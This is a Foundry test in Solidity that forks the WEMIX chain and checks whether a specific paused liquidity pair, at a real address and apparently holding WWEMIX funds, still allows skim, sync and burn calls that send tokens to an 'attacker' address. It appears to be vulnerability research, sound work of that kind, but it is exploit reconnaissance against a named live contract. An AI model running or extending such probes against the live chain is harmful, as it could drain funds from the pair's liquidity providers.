// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256);}
interface IPair {
    function getReserves() external view returns (uint112,uint112,uint32);
    function token0() external view returns (address); function token1() external view returns (address);
    function skim(address) external; function sync() external; function paused() external view returns (bool);
    function burn(address) external returns (uint256,uint256);
}
contract PausedLeak is Test {
    address constant P1=0x00caEc2e118AbC4c510440A8D1ac8565Fec0180C; // WWEMIX/WEMIX$ PAUSED, holds ~20971 WWEMIX
    function setUp() public { vm.createSelectFork("wemix", 121821051); }
    function testPausedSkimSyncBurn() public {
        assertTrue(IPair(P1).paused());
        address t0=IPair(P1).token0(); address t1=IPair(P1).token1();
        address atk=address(0xDEAD);
        uint256 b0=IERC20(t0).balanceOf(atk); uint256 b1=IERC20(t1).balanceOf(atk);
        // skim on paused pair
        try IPair(P1).skim(atk){ emit log("skim OK on paused"); } catch { emit log("skim reverts on paused"); }
        emit log_named_uint("skim t0 gained", IERC20(t0).balanceOf(atk)-b0);
        emit log_named_uint("skim t1 gained", IERC20(t1).balanceOf(atk)-b1);
        // sync
        try IPair(P1).sync(){ emit log("sync OK on paused"); } catch { emit log("sync reverts on paused"); }
        // burn without LP -> should get nothing or revert
        try IPair(P1).burn(atk) returns(uint256 a,uint256 b){ emit log_named_uint("burn t0",a); emit log_named_uint("burn t1",b);} catch { emit log("burn reverts (no LP / paused)"); }
    }
}
